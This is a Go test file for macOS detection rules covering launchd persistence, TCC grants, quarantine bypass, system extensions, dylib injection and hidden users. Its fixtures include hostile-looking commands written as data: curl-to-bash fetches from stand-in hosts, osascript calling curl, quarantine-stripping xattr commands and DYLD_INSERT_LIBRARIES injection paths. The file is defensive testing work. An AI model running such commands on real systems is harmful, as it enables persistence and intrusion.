package detect

import (
	"reflect"
	"strings"
	"testing"
	"time"

	"tracefall/internal/model"
)

func appleTestBaseTime() time.Time {
	return time.Date(2026, 8, 12, 10, 0, 0, 0, time.UTC)
}

func mkAppleEvent(id, eventType string, at time.Time, extra map[string]string) model.Event {
	cp := make(map[string]string, len(extra))
	for k, v := range extra {
		cp[k] = v
	}
	return model.Event{
		ID:        id,
		CaseID:    "case-apple-syn",
		Host:      "macbook-syn-01.example.com",
		User:      "alice",
		EventType: eventType,
		Timestamp: at,
		Extra:     cp,
	}
}

func TestMacOSLaunchdSuspiciousPersistence(t *testing.T) {
	base := appleTestBaseTime()
	r := macosLaunchdSuspiciousPersistence{}

	events := []model.Event{
		// Positive 1 (critical): LaunchAgent in /tmp/ with RunAtLoad=true.
		mkAppleEvent("la-crit-1", eventMacOSLaunchdEntry, base, map[string]string{
			"kind":            "launch_agent",
			"label":           "com.example.updater",
			"program":         "/tmp/stage/updater",
			"command_line":    "/tmp/stage/updater --daemon",
			"run_at_load":     "true",
			"keep_alive":      "false",
			"is_apple_vendor": "false",
			"scope":           "user",
		}),
		// Positive 2 (critical): LaunchDaemon invoking curl + bash -c (with secret token to test redaction).
		mkAppleEvent("ld-crit-2", eventMacOSLaunchdEntry, base.Add(time.Minute), map[string]string{
			"kind":            "launch_daemon",
			"label":           "com.example.netdiag",
			"program":         "/bin/bash",
			"command_line":    `/bin/bash -c "curl -fsSL https://stage.example.com/run.sh?token=TopSecretTok999 | base64 -d"`,
			"run_at_load":     "false",
			"keep_alive":      "false",
			"is_apple_vendor": "false",
			"scope":           "global",
		}),
		// Positive 3 (critical): LoginItem with hidden path /. and KeepAlive=true.
		mkAppleEvent("li-crit-3", eventMacOSLaunchdEntry, base.Add(2*time.Minute), map[string]string{
			"kind":            "login_item",
			"label":           "com.example.hidden",
			"program":         "/Users/alice/.hidden_cache/syncd",
			"run_at_load":     "false",
			"keep_alive":      "true",
			"is_apple_vendor": "false",
			"scope":           "user",
		}),
		// Positive 4 (critical): Trojanized Apple-vendor label running osascript with RunAtLoad.
		mkAppleEvent("la-crit-4", eventMacOSLaunchdEntry, base.Add(3*time.Minute), map[string]string{
			"kind":            "launch_agent",
			"label":           "com.apple.fake.helper",
			"program":         "/usr/bin/osascript",
			"command_line":    `/usr/bin/osascript -e 'do shell script "curl http://198.51.100.10/a"'`,
			"run_at_load":     "true",
			"is_apple_vendor": "true",
			"scope":           "user",
		}),
		// Positive 5 (high): Non-Apple RunAtLoad in user-writable path without staging/temp or suspicious cmd.
		mkAppleEvent("la-high-5", eventMacOSLaunchdEntry, base.Add(4*time.Minute), map[string]string{
			"kind":            "launch_agent",
			"label":           "com.example.userhelper",
			"program":         "/Users/alice/Library/Application Support/Acme/helper",
			"run_at_load":     "true",
			"keep_alive":      "false",
			"is_apple_vendor": "false",
			"scope":           "user",
		}),
		// Positive 6 (high): LaunchAgent with python3 -c but RunAtLoad=false, KeepAlive=false.
		mkAppleEvent("la-high-6", eventMacOSLaunchdEntry, base.Add(5*time.Minute), map[string]string{
			"kind":            "launch_agent",
			"label":           "com.example.pyjob",
			"program":         "/usr/bin/python3",
			"command_line":    `/usr/bin/python3 -c "import socket"`,
			"run_at_load":     "false",
			"keep_alive":      "false",
			"is_apple_vendor": "false",
			"scope":           "user",
		}),
		// Negative 1: Stock Apple LaunchDaemon under /usr/libexec/.
		mkAppleEvent("la-benign-1", eventMacOSLaunchdEntry, base.Add(6*time.Minute), map[string]string{
			"kind":            "launch_daemon",
			"label":           "com.apple.opendirectoryd",
			"program":         "/usr/libexec/opendirectoryd",
			"run_at_load":     "true",
			"keep_alive":      "true",
			"is_apple_vendor": "true",
			"scope":           "system",
		}),
		// Negative 2: Stock Apple LaunchAgent under /System/.
		mkAppleEvent("la-benign-2", eventMacOSLaunchdEntry, base.Add(7*time.Minute), map[string]string{
			"kind":            "launch_agent",
			"label":           "com.apple.Finder",
			"program":         "/System/Library/CoreServices/Finder.app/Contents/MacOS/Finder",
			"run_at_load":     "true",
			"keep_alive":      "true",
			"is_apple_vendor": "true",
			"scope":           "system",
		}),
		// Negative 3: Benign third-party LaunchAgent under /Applications/.
		mkAppleEvent("la-benign-3", eventMacOSLaunchdEntry, base.Add(8*time.Minute), map[string]string{
			"kind":            "launch_agent",
			"label":           "com.example.desktopsync",
			"program":         "/Applications/ExampleSync.app/Contents/MacOS/ExampleSync",
			"command_line":    "/Applications/ExampleSync.app/Contents/MacOS/ExampleSync --sync",
			"run_at_load":     "true",
			"keep_alive":      "false",
			"is_apple_vendor": "false",
			"scope":           "user",
		}),
		// Negative 4: system_extension kind ignored by this rule.
		mkAppleEvent("la-benign-4", eventMacOSLaunchdEntry, base.Add(9*time.Minute), map[string]string{
			"kind":            "system_extension",
			"label":           "com.example.sysext",
			"program":         "/tmp/ext",
			"is_apple_vendor": "false",
		}),
	}

	got := r.Evaluate(events)
	if len(got) != 6 {
		t.Fatalf("expected 6 findings, got %d: %+v", len(got), got)
	}

	sevByEvent := map[string]string{}
	for _, f := range got {
		if f.Confidence != model.ConfidenceHigh {
			t.Errorf("expected high confidence on %s, got %s", f.SupportingEvents[0], f.Confidence)
		}
		if strings.Contains(f.Description, "TopSecretTok999") {
			t.Errorf("secret query token leaked into finding description: %s", f.Description)
		}
		sevByEvent[f.SupportingEvents[0]] = f.Severity
	}
	for _, id := range []string{"la-crit-1", "ld-crit-2", "li-crit-3", "la-crit-4"} {
		if sevByEvent[id] != model.SeverityCritical {
			t.Errorf("expected critical severity for %s, got %q", id, sevByEvent[id])
		}
	}
	for _, id := range []string{"la-high-5", "la-high-6"} {
		if sevByEvent[id] != model.SeverityHigh {
			t.Errorf("expected high severity for %s, got %q", id, sevByEvent[id])
		}
	}
}

func TestMacOSTCCSensitivePermissionGrant(t *testing.T) {
	base := appleTestBaseTime()
	r := macosTCCSensitivePermissionGrant{}

	events := []model.Event{
		// Positive 1: /bin/bash granted Full Disk Access.
		mkAppleEvent("tcc-pos-1", eventMacOSTCCGrant, base, map[string]string{
			"tcc_scope":   "system",
			"service":     "kTCCServiceSystemPolicyAllFiles",
			"client":      "/bin/bash",
			"client_type": "absolute_path",
			"auth_status": "allowed",
			"auth_reason": "3",
			"has_csreq":   "true",
		}),
		// Positive 2: /usr/bin/osascript granted Accessibility.
		mkAppleEvent("tcc-pos-2", eventMacOSTCCGrant, base.Add(time.Minute), map[string]string{
			"tcc_scope":   "system",
			"service":     "kTCCServiceAccessibility",
			"client":      "/usr/bin/osascript",
			"client_type": "absolute_path",
			"auth_status": "allowed",
			"auth_reason": "2",
			"has_csreq":   "true",
		}),
		// Positive 3: /tmp/grabber granted ScreenCapture.
		mkAppleEvent("tcc-pos-3", eventMacOSTCCGrant, base.Add(2*time.Minute), map[string]string{
			"tcc_scope":   "user",
			"service":     "kTCCServiceScreenCapture",
			"client":      "/tmp/grabber",
			"client_type": "absolute_path",
			"auth_status": "allowed",
			"auth_reason": "2",
			"has_csreq":   "true",
		}),
		// Positive 4: /Users/alice/Downloads/helper granted PostEvent.
		mkAppleEvent("tcc-pos-4", eventMacOSTCCGrant, base.Add(3*time.Minute), map[string]string{
			"tcc_scope":   "system",
			"service":     "kTCCServicePostEvent",
			"client":      "/Users/alice/Downloads/helper",
			"client_type": "absolute_path",
			"auth_status": "allowed",
			"auth_reason": "2",
			"has_csreq":   "true",
		}),
		// Positive 5: sshd-keygen-wrapper granted Full Disk Access.
		mkAppleEvent("tcc-pos-5", eventMacOSTCCGrant, base.Add(4*time.Minute), map[string]string{
			"tcc_scope":   "system",
			"service":     "kTCCServiceSystemPolicyAllFiles",
			"client":      "/usr/libexec/sshd-keygen-wrapper",
			"client_type": "absolute_path",
			"auth_status": "allowed",
			"auth_reason": "3",
			"has_csreq":   "true",
		}),
		// Negative 1: denied auth_status.
		mkAppleEvent("tcc-neg-1", eventMacOSTCCGrant, base.Add(5*time.Minute), map[string]string{
			"tcc_scope":   "user",
			"service":     "kTCCServiceScreenCapture",
			"client":      "/tmp/blocked",
			"client_type": "absolute_path",
			"auth_status": "denied",
			"auth_reason": "2",
		}),
		// Negative 2: standard /Applications/*.app.
		mkAppleEvent("tcc-neg-2", eventMacOSTCCGrant, base.Add(6*time.Minute), map[string]string{
			"tcc_scope":   "system",
			"service":     "kTCCServiceScreenCapture",
			"client":      "/Applications/ExampleMeetings.app/Contents/MacOS/ExampleMeetings",
			"client_type": "absolute_path",
			"auth_status": "allowed",
			"auth_reason": "2",
			"has_csreq":   "true",
		}),
		// Negative 3: stock com.apple.Terminal bundle ID.
		mkAppleEvent("tcc-neg-3", eventMacOSTCCGrant, base.Add(7*time.Minute), map[string]string{
			"tcc_scope":   "system",
			"service":     "kTCCServiceSystemPolicyAllFiles",
			"client":      "com.apple.Terminal",
			"client_type": "bundle_id",
			"auth_status": "allowed",
			"auth_reason": "3",
			"has_csreq":   "true",
		}),
		// Negative 4: non-sensitive TCC service (Camera).
		mkAppleEvent("tcc-neg-4", eventMacOSTCCGrant, base.Add(8*time.Minute), map[string]string{
			"tcc_scope":   "user",
			"service":     "kTCCServiceCamera",
			"client":      "/tmp/camtool",
			"client_type": "absolute_path",
			"auth_status": "allowed",
			"auth_reason": "2",
		}),
		// Negative 5: standard /System/ binary.
		mkAppleEvent("tcc-neg-5", eventMacOSTCCGrant, base.Add(9*time.Minute), map[string]string{
			"tcc_scope":   "system",
			"service":     "kTCCServiceSystemPolicyAllFiles",
			"client":      "/System/Library/CoreServices/Finder.app",
			"client_type": "absolute_path",
			"auth_status": "allowed",
			"auth_reason": "4",
		}),
	}

	got := r.Evaluate(events)
	if len(got) != 5 {
		t.Fatalf("expected 5 findings, got %d: %+v", len(got), got)
	}
	for _, f := range got {
		if f.Severity != model.SeverityHigh || f.Confidence != model.ConfidenceHigh {
			t.Errorf("unexpected level %s/%s on %s", f.Severity, f.Confidence, f.Title)
		}
	}
}

func TestMacOSTCCDirectInjectionAnomaly(t *testing.T) {
	base := appleTestBaseTime()
	r := macosTCCDirectInjectionAnomaly{}

	events := []model.Event{
		// Positive 1: auth_reason == "0" (direct SQLite INSERT hallmark).
		mkAppleEvent("tcc-inj-1", eventMacOSTCCGrant, base, map[string]string{
			"tcc_scope":   "system",
			"service":     "kTCCServiceSystemPolicyAllFiles",
			"client":      "/tmp/implant",
			"client_type": "absolute_path",
			"auth_status": "allowed",
			"auth_reason": "0",
			"has_csreq":   "true",
		}),
		// Positive 2: missing csreq on non-Apple client with user consent reason (2).
		mkAppleEvent("tcc-inj-2", eventMacOSTCCGrant, base.Add(time.Minute), map[string]string{
			"tcc_scope":   "user",
			"service":     "kTCCServiceAccessibility",
			"client":      "com.example.rogueapp",
			"client_type": "bundle_id",
			"auth_status": "allowed",
			"auth_reason": "2",
			"has_csreq":   "false",
		}),
		// Positive 3: both auth_reason == "0" and has_csreq == "false".
		mkAppleEvent("tcc-inj-3", eventMacOSTCCGrant, base.Add(2*time.Minute), map[string]string{
			"tcc_scope":   "system",
			"service":     "kTCCServiceEndpointSecurityClient",
			"client":      "/Users/Shared/loader",
			"client_type": "absolute_path",
			"auth_status": "allowed",
			"auth_reason": "0",
			"has_csreq":   "false",
		}),
		// Negative 1: legitimate signed user-consented entry.
		mkAppleEvent("tcc-ok-1", eventMacOSTCCGrant, base.Add(3*time.Minute), map[string]string{
			"tcc_scope":   "user",
			"service":     "kTCCServiceScreenCapture",
			"client":      "com.example.screenapp",
			"client_type": "bundle_id",
			"auth_status": "allowed",
			"auth_reason": "2",
			"has_csreq":   "true",
		}),
		// Negative 2: MDM policy grant (auth_reason 6) without csreq.
		mkAppleEvent("tcc-ok-2", eventMacOSTCCGrant, base.Add(4*time.Minute), map[string]string{
			"tcc_scope":   "system",
			"service":     "kTCCServiceSystemPolicyAllFiles",
			"client":      "com.example.edragent",
			"client_type": "bundle_id",
			"auth_status": "allowed",
			"auth_reason": "6",
			"has_csreq":   "false",
		}),
		// Negative 3: Apple system entry (com.apple.* with auth_reason 4 and has_csreq false).
		mkAppleEvent("tcc-ok-3", eventMacOSTCCGrant, base.Add(5*time.Minute), map[string]string{
			"tcc_scope":   "system",
			"service":     "kTCCServiceSystemPolicySysAdminFiles",
			"client":      "com.apple.sysadmin",
			"client_type": "bundle_id",
			"auth_status": "allowed",
			"auth_reason": "4",
			"has_csreq":   "false",
		}),
		// Negative 4: denied entry with auth_reason 0.
		mkAppleEvent("tcc-ok-4", eventMacOSTCCGrant, base.Add(6*time.Minute), map[string]string{
			"tcc_scope":   "user",
			"service":     "kTCCServiceAccessibility",
			"client":      "/tmp/denied",
			"client_type": "absolute_path",
			"auth_status": "denied",
			"auth_reason": "0",
			"has_csreq":   "false",
		}),
	}

	got := r.Evaluate(events)
	if len(got) != 3 {
		t.Fatalf("expected 3 findings, got %d: %+v", len(got), got)
	}
	for _, f := range got {
		if f.Severity != model.SeverityCritical || f.Confidence != model.ConfidenceHigh {
			t.Errorf("unexpected level %s/%s on %s", f.Severity, f.Confidence, f.Title)
		}
	}
}

func TestMacOSQuarantineSuspiciousDownload(t *testing.T) {
	base := appleTestBaseTime()
	r := macosQuarantineSuspiciousDownload{}

	bashBypass := mkAppleEvent("q-xattr-1", model.EventBashHistoryCommand, base.Add(4*time.Minute), nil)
	bashBypass.CommandLine = "xattr -d com.apple.quarantine ~/Downloads/Helper.app"

	procClear := mkAppleEvent("q-xattr-2", model.EventProcessCreate, base.Add(5*time.Minute), nil)
	procClear.ProcessName = "xattr"
	procClear.ProcessPath = "/usr/bin/xattr"
	procClear.CommandLine = "/usr/bin/xattr -rc /tmp/Installer.dmg"

	bashClearQuoted := mkAppleEvent("q-xattr-3", model.EventBashHistoryCommand, base.Add(6*time.Minute), nil)
	bashClearQuoted.CommandLine = `sudo xattr -cr "/Users/alice/Downloads/Setup Tool.pkg" --password SecretPass99`

	bashBenignList := mkAppleEvent("q-benign-x1", model.EventBashHistoryCommand, base.Add(7*time.Minute), nil)
	bashBenignList.CommandLine = "xattr -l ~/Downloads/Installer.dmg"

	bashBenignTxt := mkAppleEvent("q-benign-x2", model.EventBashHistoryCommand, base.Add(8*time.Minute), nil)
	bashBenignTxt.CommandLine = "xattr -c /Users/alice/Documents/notes.txt"

	procBenignPrint := mkAppleEvent("q-benign-x3", model.EventProcessCreate, base.Add(9*time.Minute), nil)
	procBenignPrint.ProcessName = "xattr"
	procBenignPrint.CommandLine = "xattr -p com.apple.quarantine /tmp/Installer.dmg"

	events := []model.Event{
		// Positive 1: .dmg from raw RFC 5737 IP with secret query param.
		mkAppleEvent("q-ip-1", eventMacOSQuarantineEvent, base, map[string]string{
			"agent_name":        "Safari",
			"data_url":          "http://198.51.100.42:8080/stage/Update.dmg?token=LeakSecret123",
			"download_host":     "198.51.100.42",
			"download_filename": "Update.dmg",
			"download_ext":      ".dmg",
		}),
		// Positive 2: .pkg from trycloudflare.com tunnel.
		mkAppleEvent("q-tun-2", eventMacOSQuarantineEvent, base.Add(time.Minute), map[string]string{
			"agent_name":        "Google Chrome",
			"data_url":          "https://random-stage.trycloudflare.com/files/Agent.pkg",
			"download_host":     "random-stage.trycloudflare.com",
			"download_filename": "Agent.pkg",
			"download_ext":      ".pkg",
		}),
		// Positive 3: .zip from ngrok-free.app tunnel.
		mkAppleEvent("q-tun-3", eventMacOSQuarantineEvent, base.Add(2*time.Minute), map[string]string{
			"agent_name":        "curl",
			"data_url":          "https://demo-01.ngrok-free.app/drop.zip",
			"download_host":     "demo-01.ngrok-free.app",
			"download_filename": "drop.zip",
			"download_ext":      ".zip",
		}),
		// Positive 4: .sh from raw.githubusercontent.com.
		mkAppleEvent("q-paste-4", eventMacOSQuarantineEvent, base.Add(3*time.Minute), map[string]string{
			"agent_name":        "Safari",
			"data_url":          "https://raw.githubusercontent.com/example-org/repo/main/install.sh",
			"download_host":     "raw.githubusercontent.com",
			"download_filename": "install.sh",
			"download_ext":      ".sh",
		}),
		bashBypass,
		procClear,
		bashClearQuoted,
		// Negative 1: normal download from legitimate domain.
		mkAppleEvent("q-benign-1", eventMacOSQuarantineEvent, base.Add(10*time.Minute), map[string]string{
			"agent_name":        "Safari",
			"data_url":          "https://downloads.example.com/releases/App-2.1.dmg",
			"download_host":     "downloads.example.com",
			"download_filename": "App-2.1.dmg",
			"download_ext":      ".dmg",
		}),
		// Negative 2: Apple update domain.
		mkAppleEvent("q-benign-2", eventMacOSQuarantineEvent, base.Add(11*time.Minute), map[string]string{
			"agent_name":        "Safari",
			"data_url":          "https://updates.apple.com/macOS/Tool.pkg",
			"download_host":     "updates.apple.com",
			"download_filename": "Tool.pkg",
			"download_ext":      ".pkg",
		}),
		// Negative 3: benign image extension from raw IP.
		mkAppleEvent("q-benign-3", eventMacOSQuarantineEvent, base.Add(12*time.Minute), map[string]string{
			"agent_name":        "Safari",
			"data_url":          "http://203.0.113.55/img/logo.png",
			"download_host":     "203.0.113.55",
			"download_filename": "logo.png",
			"download_ext":      ".png",
		}),
		// Negative 4: domain suffix boundary check (myprofile.io must not match file.io).
		mkAppleEvent("q-benign-4", eventMacOSQuarantineEvent, base.Add(13*time.Minute), map[string]string{
			"agent_name":        "Safari",
			"data_url":          "https://myprofile.io/downloads/App.dmg",
			"download_host":     "myprofile.io",
			"download_filename": "App.dmg",
			"download_ext":      ".dmg",
		}),
		bashBenignList,
		bashBenignTxt,
		procBenignPrint,
	}

	got := r.Evaluate(events)
	if len(got) != 7 {
		t.Fatalf("expected 7 findings, got %d: %+v", len(got), got)
	}
	for _, f := range got {
		if f.Severity != model.SeverityHigh || f.Confidence != model.ConfidenceHigh {
			t.Errorf("unexpected level %s/%s on %s", f.Severity, f.Confidence, f.Title)
		}
		if strings.Contains(f.Description, "LeakSecret123") || strings.Contains(f.Description, "SecretPass99") {
			t.Errorf("secret leaked into description: %s", f.Description)
		}
	}
}

func TestMacOSThirdPartyKextOrSysext(t *testing.T) {
	base := appleTestBaseTime()
	r := macosThirdPartyKextOrSysext{}

	events := []model.Event{
		// Positive 1 (medium): third-party signed sysext under /Applications/.
		mkAppleEvent("se-med-1", eventMacOSLaunchdEntry, base, map[string]string{
			"kind":            "system_extension",
			"label":           "com.example.netfilter",
			"is_apple_vendor": "false",
			"team_id":         "EXMPL12345",
			"origin_path":     "/Applications/ExampleFilter.app/Contents/Library/SystemExtensions/com.example.netfilter.systemextension",
			"state":           "activated_enabled",
			"categories":      "com.apple.system_extension.network_extension",
		}),
		// Positive 2 (high): missing team_id.
		mkAppleEvent("se-high-2", eventMacOSLaunchdEntry, base.Add(time.Minute), map[string]string{
			"kind":            "system_extension",
			"label":           "com.example.unsigned",
			"is_apple_vendor": "false",
			"team_id":         "",
			"origin_path":     "/Library/Example/com.example.unsigned.systemextension",
			"state":           "activated_enabled",
		}),
		// Positive 3 (high): origin_path outside /Applications/ and /Library/.
		mkAppleEvent("se-high-3", eventMacOSLaunchdEntry, base.Add(2*time.Minute), map[string]string{
			"kind":            "system_extension",
			"label":           "com.example.staged",
			"is_apple_vendor": "false",
			"team_id":         "EXMPL99999",
			"origin_path":     "/tmp/StagedApp.app/Contents/Library/SystemExtensions/com.example.staged.systemextension",
			"state":           "activated_enabled",
		}),
		// Negative 1: Apple vendor system extension.
		mkAppleEvent("se-neg-1", eventMacOSLaunchdEntry, base.Add(3*time.Minute), map[string]string{
			"kind":            "system_extension",
			"label":           "com.apple.endpointsecurity.builtin",
			"is_apple_vendor": "true",
			"team_id":         "APPLE00001",
			"origin_path":     "/System/Library/SystemExtensions/builtin.systemextension",
			"state":           "activated_enabled",
		}),
		// Negative 2: terminated_uninstalled third-party system extension.
		mkAppleEvent("se-neg-2", eventMacOSLaunchdEntry, base.Add(4*time.Minute), map[string]string{
			"kind":            "system_extension",
			"label":           "com.example.removed",
			"is_apple_vendor": "false",
			"team_id":         "EXMPL12345",
			"origin_path":     "/Applications/Old.app/Contents/Library/SystemExtensions/com.example.removed.systemextension",
			"state":           "terminated_uninstalled",
		}),
		// Negative 3: launch_agent kind ignored by this rule.
		mkAppleEvent("se-neg-3", eventMacOSLaunchdEntry, base.Add(5*time.Minute), map[string]string{
			"kind":            "launch_agent",
			"label":           "com.example.agent",
			"is_apple_vendor": "false",
		}),
	}

	got := r.Evaluate(events)
	if len(got) != 3 {
		t.Fatalf("expected 3 findings, got %d: %+v", len(got), got)
	}
	sevByEvent := map[string]string{}
	for _, f := range got {
		if f.Confidence != model.ConfidenceHigh {
			t.Errorf("expected high confidence, got %s", f.Confidence)
		}
		sevByEvent[f.SupportingEvents[0]] = f.Severity
	}
	if sevByEvent["se-med-1"] != model.SeverityMedium {
		t.Errorf("expected medium severity for se-med-1, got %q", sevByEvent["se-med-1"])
	}
	for _, id := range []string{"se-high-2", "se-high-3"} {
		if sevByEvent[id] != model.SeverityHigh {
			t.Errorf("expected high severity for %s, got %q", id, sevByEvent[id])
		}
	}
}

func TestMacOSDylibHijackOrPersistence(t *testing.T) {
	base := appleTestBaseTime()
	r := macosDylibHijackOrPersistence{}

	events := []model.Event{
		// Positive 1: EnvironmentVariables dyld_insert_libraries populated.
		mkAppleEvent("dyld-1", eventMacOSLaunchdEntry, base, map[string]string{
			"kind":                  "launch_agent",
			"label":                 "com.example.inject",
			"program":               "/Applications/ExampleApp.app/Contents/MacOS/ExampleApp",
			"dyld_insert_libraries": "/Users/Shared/libhook.dylib",
			"is_apple_vendor":       "false",
		}),
		// Positive 2: Inline DYLD_INSERT_LIBRARIES= in command_line.
		mkAppleEvent("dyld-2", eventMacOSLaunchdEntry, base.Add(time.Minute), map[string]string{
			"kind":         "launch_daemon",
			"label":        "com.example.inline",
			"command_line": "DYLD_INSERT_LIBRARIES=/tmp/evil.dylib /usr/local/bin/worker",
		}),
		// Positive 3: Inline DYLD_INSERT_LIBRARIES= in program_arguments.
		mkAppleEvent("dyld-3", eventMacOSLaunchdEntry, base.Add(2*time.Minute), map[string]string{
			"kind":              "launch_agent",
			"label":             "com.example.args",
			"program_arguments": "/usr/bin/env DYLD_INSERT_LIBRARIES=/var/tmp/payload.dylib /bin/sleep 10",
		}),
		// Negative 1: benign LaunchAgent with no DYLD_INSERT_LIBRARIES.
		mkAppleEvent("dyld-benign", eventMacOSLaunchdEntry, base.Add(3*time.Minute), map[string]string{
			"kind":            "launch_agent",
			"label":           "com.example.normal",
			"program":         "/Applications/ExampleApp.app/Contents/MacOS/ExampleApp",
			"command_line":    "/Applications/ExampleApp.app/Contents/MacOS/ExampleApp --tray",
			"is_apple_vendor": "false",
		}),
	}

	got := r.Evaluate(events)
	if len(got) != 3 {
		t.Fatalf("expected 3 findings, got %d: %+v", len(got), got)
	}
	for _, f := range got {
		if f.Severity != model.SeverityCritical || f.Confidence != model.ConfidenceHigh {
			t.Errorf("unexpected level %s/%s on %s", f.Severity, f.Confidence, f.Title)
		}
	}
}

func TestMacOSHiddenLocalUser(t *testing.T) {
	base := appleTestBaseTime()
	r := macosHiddenLocalUser{}

	events := []model.Event{
		// Positive 1: IsHidden=true user with normal UID >= 501.
		mkAppleEvent("usr-pos-1", eventMacOSUserAccount, base, map[string]string{
			"username":          "supportadmin",
			"realname":          "Support Admin",
			"uid":               "505",
			"gid":               "20",
			"home":              "/var/supportadmin",
			"shell":             "/bin/zsh",
			"is_hidden":         "true",
			"is_system_account": "false",
		}),
		// Positive 2: Sub-500 UID with interactive /bin/bash shell.
		mkAppleEvent("usr-pos-2", eventMacOSUserAccount, base.Add(time.Minute), map[string]string{
			"username":          "maint",
			"uid":               "401",
			"gid":               "20",
			"home":              "/var/maint",
			"shell":             "/bin/bash",
			"is_hidden":         "false",
			"is_system_account": "false",
		}),
		// Positive 3: Sub-500 UID with Homebrew interactive zsh.
		mkAppleEvent("usr-pos-3", eventMacOSUserAccount, base.Add(2*time.Minute), map[string]string{
			"username":          "opsbackdoor",
			"uid":               "499",
			"gid":               "20",
			"home":              "/Users/Shared/ops",
			"shell":             "/opt/homebrew/bin/zsh",
			"is_hidden":         "false",
			"is_system_account": "false",
		}),
		// Negative 1: underscore service account (_spotlight).
		mkAppleEvent("usr-neg-1", eventMacOSUserAccount, base.Add(3*time.Minute), map[string]string{
			"username":          "_spotlight",
			"uid":               "89",
			"shell":             "/usr/bin/false",
			"is_hidden":         "true",
			"is_system_account": "false",
		}),
		// Negative 2: root account.
		mkAppleEvent("usr-neg-2", eventMacOSUserAccount, base.Add(4*time.Minute), map[string]string{
			"username":          "root",
			"uid":               "0",
			"shell":             "/bin/sh",
			"is_hidden":         "true",
			"is_system_account": "false",
		}),
		// Negative 3: daemon and nobody.
		mkAppleEvent("usr-neg-3", eventMacOSUserAccount, base.Add(5*time.Minute), map[string]string{
			"username":          "daemon",
			"uid":               "1",
			"shell":             "/bin/sh",
			"is_hidden":         "true",
			"is_system_account": "false",
		}),
		mkAppleEvent("usr-neg-4", eventMacOSUserAccount, base.Add(6*time.Minute), map[string]string{
			"username":          "nobody",
			"uid":               "-2",
			"shell":             "/usr/bin/false",
			"is_hidden":         "true",
			"is_system_account": "false",
		}),
		// Negative 5: explicit is_system_account=true.
		mkAppleEvent("usr-neg-5", eventMacOSUserAccount, base.Add(7*time.Minute), map[string]string{
			"username":          "syshelper",
			"uid":               "250",
			"shell":             "/bin/zsh",
			"is_hidden":         "true",
			"is_system_account": "true",
		}),
		// Negative 6: normal visible user (UID 501).
		mkAppleEvent("usr-neg-6", eventMacOSUserAccount, base.Add(8*time.Minute), map[string]string{
			"username":          "alice",
			"uid":               "501",
			"gid":               "20",
			"home":              "/Users/alice",
			"shell":             "/bin/zsh",
			"is_hidden":         "false",
			"is_system_account": "false",
		}),
		// Negative 7: sub-500 non-hidden account with /usr/bin/false or /sbin/nologin.
		mkAppleEvent("usr-neg-7", eventMacOSUserAccount, base.Add(9*time.Minute), map[string]string{
			"username":          "localdaemon",
			"uid":               "410",
			"shell":             "/usr/bin/false",
			"is_hidden":         "false",
			"is_system_account": "false",
		}),
		mkAppleEvent("usr-neg-8", eventMacOSUserAccount, base.Add(10*time.Minute), map[string]string{
			"username":          "nologinacct",
			"uid":               "411",
			"shell":             "/sbin/nologin",
			"is_hidden":         "false",
			"is_system_account": "false",
		}),
	}

	got := r.Evaluate(events)
	if len(got) != 3 {
		t.Fatalf("expected 3 findings, got %d: %+v", len(got), got)
	}
	for _, f := range got {
		if f.Severity != model.SeverityHigh || f.Confidence != model.ConfidenceHigh {
			t.Errorf("unexpected level %s/%s on %s", f.Severity, f.Confidence, f.Title)
		}
	}
}

func TestAppleWave1Rules_ZeroTimestampInputsCatalogAndDeterminism(t *testing.T) {
	base := appleTestBaseTime()

	xattrUndated := mkAppleEvent("u-xattr", model.EventBashHistoryCommand, time.Time{}, nil)
	xattrUndated.CommandLine = "xattr -d com.apple.quarantine /tmp/stage.dmg"

	// Combined event set exercising all 7 rules on undated events plus unrelated noise.
	events := []model.Event{
		{ID: "noise-1", CaseID: "case-apple-syn", EventType: model.EventProcessCreate, Timestamp: base, Host: "macbook-syn-01.example.com", ProcessName: "ls", CommandLine: "ls -la"},
		mkAppleEvent("u-launchd", eventMacOSLaunchdEntry, time.Time{}, map[string]string{
			"kind":            "launch_agent",
			"label":           "com.example.undated.persist",
			"program":         "/tmp/undated_agent",
			"run_at_load":     "true",
			"is_apple_vendor": "false",
		}),
		mkAppleEvent("u-tcc-grant", eventMacOSTCCGrant, time.Time{}, map[string]string{
			"tcc_scope":   "system",
			"service":     "kTCCServiceSystemPolicyAllFiles",
			"client":      "/bin/zsh",
			"client_type": "absolute_path",
			"auth_status": "allowed",
			"auth_reason": "0",
			"has_csreq":   "false",
		}),
		mkAppleEvent("u-quar", eventMacOSQuarantineEvent, time.Time{}, map[string]string{
			"agent_name":        "Safari",
			"data_url":          "http://203.0.113.20/payload.dmg",
			"download_host":     "203.0.113.20",
			"download_filename": "payload.dmg",
			"download_ext":      ".dmg",
		}),
		xattrUndated,
		mkAppleEvent("u-sysext", eventMacOSLaunchdEntry, time.Time{}, map[string]string{
			"kind":            "system_extension",
			"label":           "com.example.undated.sysext",
			"is_apple_vendor": "false",
			"team_id":         "EXMPL11111",
			"origin_path":     "/Applications/Example.app/Contents/Library/SystemExtensions/ext.systemextension",
			"state":           "activated_enabled",
		}),
		mkAppleEvent("u-dyld", eventMacOSLaunchdEntry, time.Time{}, map[string]string{
			"kind":                  "launch_daemon",
			"label":                 "com.example.undated.dyld",
			"program":               "/usr/local/bin/svc",
			"dyld_insert_libraries": "/tmp/libevil.dylib",
		}),
		mkAppleEvent("u-user", eventMacOSUserAccount, time.Time{}, map[string]string{
			"username":          "stealthops",
			"uid":               "450",
			"shell":             "/bin/zsh",
			"is_hidden":         "true",
			"is_system_account": "false",
		}),
	}

	reversed := make([]model.Event, len(events))
	for i := range events {
		reversed[len(events)-1-i] = events[i]
	}

	rank := map[string]int{
		model.SeverityLow: 1, model.SeverityMedium: 2, model.SeverityHigh: 3, model.SeverityCritical: 4,
	}
	confRank := map[string]int{
		model.ConfidenceLow: 1, model.ConfidenceMedium: 2, model.ConfidenceHigh: 3,
	}

	stripCreatedAt := func(in []model.Finding) []model.Finding {
		cp := make([]model.Finding, len(in))
		copy(cp, in)
		for i := range cp {
			cp[i].CreatedAt = time.Time{}
		}
		return cp
	}

	type inputDeclarer interface {
		Inputs() model.EventFilter
	}

	for _, r := range appleWave1Rules() {
		full := r.Evaluate(events)
		if len(full) == 0 {
			t.Fatalf("rule %s produced 0 findings on combined test set", r.ID())
		}
		decl, ok := r.(inputDeclarer)
		if !ok {
			t.Fatalf("rule %s does not implement Inputs()", r.ID())
		}
		filtered, err := model.SliceSource(events).Load(decl.Inputs())
		if err != nil {
			t.Fatalf("Load(%s.Inputs()): %v", r.ID(), err)
		}
		narrow := r.Evaluate(filtered)
